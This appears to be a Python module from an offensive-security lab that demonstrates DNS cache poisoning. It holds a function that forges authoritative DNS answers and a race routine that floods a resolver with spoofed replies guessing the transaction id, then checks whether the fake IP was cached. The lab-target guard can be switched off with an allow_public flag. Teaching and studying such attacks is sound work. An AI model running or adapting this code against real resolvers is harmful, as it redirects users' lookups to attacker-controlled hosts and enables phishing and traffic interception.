"""DNS cache-poisoning / forged-answer demo (lab only).

Teaches the Kaminsky-style off-path poisoning race: while a resolver waits for
the real upstream answer, an attacker floods forged responses guessing the
transaction id (and, without source-port randomization, the source port). If a
forgery matches before the real answer arrives, the resolver caches the
attacker's record.

The two deterministic pieces here are directly testable: :func:`forge_response`
builds a poisoned packet, and :func:`success_probability` quantifies why source-
port randomization matters. :func:`race` is the live lab demonstration and is
guarded to lab targets. Defenses are documented in the README: source-port
randomization, 0x20 query-name encoding, and DNSSEC.
"""

from __future__ import annotations

import random
import socket
from dataclasses import dataclass

from dnslib import QTYPE, RR, A, DNSHeader, DNSRecord

from offensive.guard import require_lab_target


def forge_response(query_wire: bytes, spoof_ip: str, ttl: int = 3600,
                   txid: int | None = None) -> bytes:
    """Craft a forged answer for a query, mapping its name to ``spoof_ip``.

    If ``txid`` is given it overrides the query's id (an off-path attacker must
    guess it). The result looks like a legitimate upstream A response.
    """
    query = DNSRecord.parse(query_wire)
    qid = query.header.id if txid is None else txid
    reply = DNSRecord(DNSHeader(id=qid, qr=1, aa=1, ra=1), q=query.q)
    reply.add_answer(RR(query.q.qname, QTYPE.A, ttl=ttl, rdata=A(spoof_ip)))
    return reply.pack()


def success_probability(forged_packets: int, txid_bits: int = 16,
                        port_random: bool = True, port_bits: int = 16) -> float:
    """Probability at least one forgery matches within one race.

    Search space is the txid space, multiplied by the source-port space when the
    resolver randomizes its query source port. ``1 - (1 - 1/space)^n``.
    """
    space = (1 << txid_bits) * ((1 << port_bits) if port_random else 1)
    n = max(0, forged_packets)
    return 1.0 - (1.0 - 1.0 / space) ** n


@dataclass
class RaceResult:
    """Outcome of a live poisoning race against a lab resolver."""

    poisoned: bool
    observed_ip: str | None
    forged_sent: int
    target: str


def _lookup(host: str, port: int, name: str, timeout: float = 2.0) -> str | None:
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.settimeout(timeout)
        sock.sendto(DNSRecord.question(name, "A").pack(), (host, port))
        try:
            data, _ = sock.recvfrom(65535)
        except socket.timeout:
            return None
    answers = [str(rr.rdata) for rr in DNSRecord.parse(data).rr if rr.rtype == QTYPE.A]
    return answers[0] if answers else None


def race(resolver_host: str, resolver_port: int, target_name: str, spoof_ip: str,
         attempts: int = 200, timeout: float = 2.0, allow_public: bool = False) -> RaceResult:
    """Run one poisoning race against a lab resolver and report the outcome.

    Sends a trigger query to force an upstream lookup, floods forged answers with
    random transaction ids at the resolver's listener port, then re-queries to
    see whether the attacker's IP was cached.
    """
    require_lab_target(resolver_host, override=allow_public)
    trigger = DNSRecord.question(target_name, "A").pack()
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.settimeout(timeout)
        sock.sendto(trigger, (resolver_host, resolver_port))
        for _ in range(attempts):
            forged = forge_response(trigger, spoof_ip, txid=random.getrandbits(16))
            sock.sendto(forged, (resolver_host, resolver_port))
    observed = _lookup(resolver_host, resolver_port, target_name, timeout)
    return RaceResult(
        poisoned=observed == spoof_ip,
        observed_ip=observed,
        forged_sent=attempts,
        target=target_name,
    )
